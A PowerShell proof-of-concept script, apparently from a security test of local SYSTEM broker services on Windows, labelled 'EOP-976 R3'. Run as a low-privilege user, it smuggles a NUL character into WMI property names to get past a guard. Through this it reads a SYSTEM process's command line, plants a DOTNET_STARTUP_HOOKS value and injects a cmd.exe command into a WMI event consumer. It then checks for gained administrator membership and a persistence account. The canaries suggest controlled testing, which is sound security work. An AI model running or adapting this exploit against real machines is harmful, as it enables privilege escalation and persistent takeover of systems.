param(
    [int]$SvcPid = 0,
    [int]$SuffixPort = 9801,
    [int]$EnvPort = 9802,
    [int]$ConsumerPort = 9803,
    [string]$HookAttack = '',
    [string]$OutDir = 'C:\eop976r3-pub\out',
    [string]$ReadyFile = '',
    [string]$DoneFile = '',
    [string]$Results = '',
    [string]$Member = 'Eop976Member',
    [string]$SystemCanary = '',
    [string]$AdminCanary = ''
)
$ErrorActionPreference = 'Continue'
$res = [ordered]@{
    label = 'EOP-976 R3 Users-only guest caller'
    startedAt = (Get-Date -Format o)
    identity = ($env:USERNAME + '@' + $env:COMPUTERNAME)
    whoami = (& whoami.exe 2>&1 | Out-String).Trim()
    isAdminInCurrentToken = [bool](((& whoami.exe /groups 2>&1) -join "`n") -match 'BUILTIN\\Administrators[^\r\n]*Enabled group')
}
function Invoke-Broker([int]$port, [string]$path, [string]$json) {
    try {
        return Invoke-RestMethod -Uri ('http://127.0.0.1:' + $port + $path) -Method Post -ContentType 'application/json' -Body $json -TimeoutSec 25
    } catch {
        return [pscustomobject]@{ ok = $false; error = $_.Exception.Message }
    }
}
function ValueOf($r) {
    try { if ($r.results -and $r.results.Count -gt 0) { return [string]$r.results[0].value } } catch { }
    return ''
}
function EntryOf($r) {
    try { if ($r.results -and $r.results.Count -gt 0) { return $r.results[0] } } catch { }
    return $null
}
function Get-CallerAdminGroupLine {
    try { return @((& net.exe localgroup administrators 2>&1) | ForEach-Object { $_.Trim() }) } catch { return @() }
}

# ---- Direct low-privilege controls (no broker).
$direct = [ordered]@{}
try {
    $p = Get-CimInstance Win32_Process -Filter ('ProcessId=' + $SvcPid) -ErrorAction Stop
    $direct['systemServiceCommandLine'] = [string]$p.CommandLine
    $direct['systemServiceCommandLineLength'] = ([string]$p.CommandLine).Length
    $direct['systemServiceMarkerSeen'] = ([string]$p.CommandLine).Contains('SYNTH-EOP976R3-SYSTEM-')
} catch { $direct['systemServiceReadError'] = $_.Exception.Message }
try { $t = [System.IO.File]::ReadAllText($SystemCanary); $direct['systemCanaryRead'] = $true; $direct['systemCanaryLength'] = $t.Length } catch { $direct['systemCanaryRead'] = $false; $direct['systemCanaryError'] = $_.Exception.Message }
try { $t = [System.IO.File]::ReadAllText($AdminCanary); $direct['adminCanaryRead'] = $true; $direct['adminCanaryLength'] = $t.Length } catch { $direct['adminCanaryRead'] = $false; $direct['adminCanaryError'] = $_.Exception.Message }
try {
    $o = Get-WmiObject -Class Win32_Environment -Filter "Name='EOP976_ENV'" -ErrorAction Stop
    $o.VariableValue = 'EOP976_DIRECT_WRITE'
    [void]$o.Put()
    $direct['directEnvWrite'] = 'no-exception'
} catch { $direct['directEnvWrite'] = 'denied: ' + $_.Exception.Message }
try {
    $c = Get-WmiObject -Namespace 'root\subscription' -Class CommandLineEventConsumer -Filter "Name='Eop976Consumer'" -ErrorAction Stop
    $c.CommandLineTemplate = 'cmd.exe /c echo EOP976_DIRECT_CONSUMER > "' + (Join-Path $OutDir 'direct-consumer.txt') + '"'
    [void]$c.Put()
    $direct['directConsumerWrite'] = 'no-exception'
} catch { $direct['directConsumerWrite'] = 'denied: ' + $_.Exception.Message }
$direct['directEnvAfter'] = [Environment]::GetEnvironmentVariable('EOP976_ENV', 'Machine')
$res['direct'] = $direct

# ---- Brokered property-name arms (fixed-guard/fixed-target SYSTEM services).
$arms = [ordered]@{}
$readAttack = Invoke-Broker $SuffixPort '/read' (@{ api = 'getpropertyvalue'; property = ('CommandLine' + [char]0 + 'Name') } | ConvertTo-Json -Compress)
$arms['readAttack'] = $readAttack
$arms['readAttackValue'] = ValueOf $readAttack
$arms['readAttackMarkerSeen'] = (ValueOf $readAttack).Contains('SYNTH-EOP976R3-SYSTEM-')
$readAllowed = Invoke-Broker $SuffixPort '/read' (@{ api = 'getpropertyvalue'; property = 'Name' } | ConvertTo-Json -Compress)
$arms['readAllowed'] = $readAllowed
$readPlain = Invoke-Broker $SuffixPort '/read' (@{ api = 'getpropertyvalue'; property = 'CommandLine' } | ConvertTo-Json -Compress)
$arms['readPlain'] = $readPlain
$readFixed = Invoke-Broker $SuffixPort '/read' (@{ api = 'getpropertyvalue'; property = 'CommandLine'; guard = 'fixed' } | ConvertTo-Json -Compress)
$arms['readFixedGuardParam'] = $readFixed

$writeEnvPlain = Invoke-Broker $EnvPort '/write' (@{ api = 'setpropertyvalue'; property = 'VariableValue'; value = 'EOP976_PLAIN_ENV_WRITE' } | ConvertTo-Json -Compress)
$arms['writeEnvPlain'] = $writeEnvPlain
$writeEnvAttack = Invoke-Broker $EnvPort '/write' (@{ api = 'setpropertyvalue'; property = ('VariableValue' + [char]0 + 'Name'); value = $HookAttack } | ConvertTo-Json -Compress)
$arms['writeEnvAttack'] = $writeEnvAttack
$arms['hookVarAfterAttack'] = [Environment]::GetEnvironmentVariable('DOTNET_STARTUP_HOOKS', 'Machine')
$arms['hookVarMatchesAttack'] = ([string]$arms['hookVarAfterAttack'] -eq $HookAttack)

$writeConsumerPlain = Invoke-Broker $ConsumerPort '/write' (@{ api = 'setpropertyvalue'; property = 'CommandLineTemplate'; value = 'cmd.exe /c echo EOP976_PLAIN_CONSUMER' } | ConvertTo-Json -Compress)
$arms['writeConsumerPlain'] = $writeConsumerPlain
$attackConsumerCmd = 'cmd.exe /c "whoami /user > "' + (Join-Path $OutDir 'consumer-attack.txt') + '" 2>&1 & echo EOP976_CONSUMER_ATTACK >> "' + (Join-Path $OutDir 'consumer-attack.txt') + '""'
$writeConsumerAttack = Invoke-Broker $ConsumerPort '/write' (@{ api = 'setpropertyvalue'; property = ('CommandLineTemplate' + [char]0 + 'Name'); value = $attackConsumerCmd } | ConvertTo-Json -Compress)
$arms['writeConsumerAttack'] = $writeConsumerAttack
$arms['writeConsumerAttackReadBack'] = [string]$writeConsumerAttack.readBack
$arms['writeConsumerAttackReadBackHasAttack'] = ([string]$writeConsumerAttack.readBack).Contains('consumer-attack.txt')
$res['arms'] = $arms

# Signal the harness to restart the vulnerable fixed broker, then wait for it.
Set-Content -LiteralPath $ReadyFile -Value ('ready ' + (Get-Date -Format o)) -Encoding UTF8
for ($i = 0; $i -lt 600; $i++) { if (Test-Path -LiteralPath $DoneFile) { break }; Start-Sleep -Milliseconds 500 }
$res['handshakeDone'] = [bool](Test-Path -LiteralPath $DoneFile)
$res['handshakeDoneContent'] = ''
try { $res['handshakeDoneContent'] = (Get-Content -LiteralPath $DoneFile -Raw) } catch { }
# Let the hook settle (it starts the persistence service which itself loads the hook).
Start-Sleep -Seconds 8
$admins = Get-CallerAdminGroupLine
$res['memberInAdministratorsAfter'] = [bool]($admins -contains $Member)
$res['admin2ExistsAfter'] = [bool](Get-LocalUser -Name 'Eop976Persist' -ErrorAction SilentlyContinue)
$res['admin2InAdministratorsAfter'] = [bool]($admins -contains 'Eop976Persist')
$res['callerTokenIsAdminAfter'] = [bool](((& whoami.exe /groups 2>&1) -join "`n") -match 'BUILTIN\\Administrators[^\r\n]*Enabled group')
try { $t = [System.IO.File]::ReadAllText($AdminCanary); $res['adminCanaryReadAfter'] = $true } catch { $res['adminCanaryReadAfter'] = $false }
try { $t = [System.IO.File]::ReadAllText($SystemCanary); $res['systemCanaryReadAfter'] = $true } catch { $res['systemCanaryReadAfter'] = $false }
$res['finishedAt'] = (Get-Date -Format o)
$res | ConvertTo-Json -Depth 30 | Set-Content -LiteralPath $Results -Encoding UTF8
exit 0
